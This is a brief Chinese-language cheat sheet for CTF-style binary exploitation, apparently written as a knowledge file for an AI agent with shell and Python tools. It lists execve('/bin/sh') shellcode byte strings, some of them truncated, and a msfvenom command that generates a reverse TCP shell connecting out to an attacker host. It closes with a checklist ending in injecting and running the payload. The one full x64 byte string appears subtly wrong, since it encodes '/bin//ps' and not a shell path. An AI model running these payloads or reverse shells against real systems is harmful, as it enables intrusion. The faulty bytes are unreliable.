---
tags: pwn,shellcode,execve,msfvenom
tools: execute_python_code, execute_shell_command
---

# Shellcode 编写

常用 shellcode: 1) execve('/bin/sh', 0, 0) — x86 (21 字节): \x31\xc0\x50\x68...; 2) x64 (27 字节): \x48\x31\xf6\x56\x48\xbf...; 3) 反向连接 shell: 使用 msfvenom 生成: msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f python. 约束: 无空字节 (NULL-free), 短 shellcode 需编码器. [x64] execve('/bin/sh') shellcode: \x31\xf6\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x70\x73\x56\x53\x54\x5f\x6a\x3b\x58\x31\xd2\x0f\x05.

## Checklist

1. 确认架构 (x86/x64); 2. 确定可用字节约束; 3. 生成/编写 shellcode; 4. 注入并执行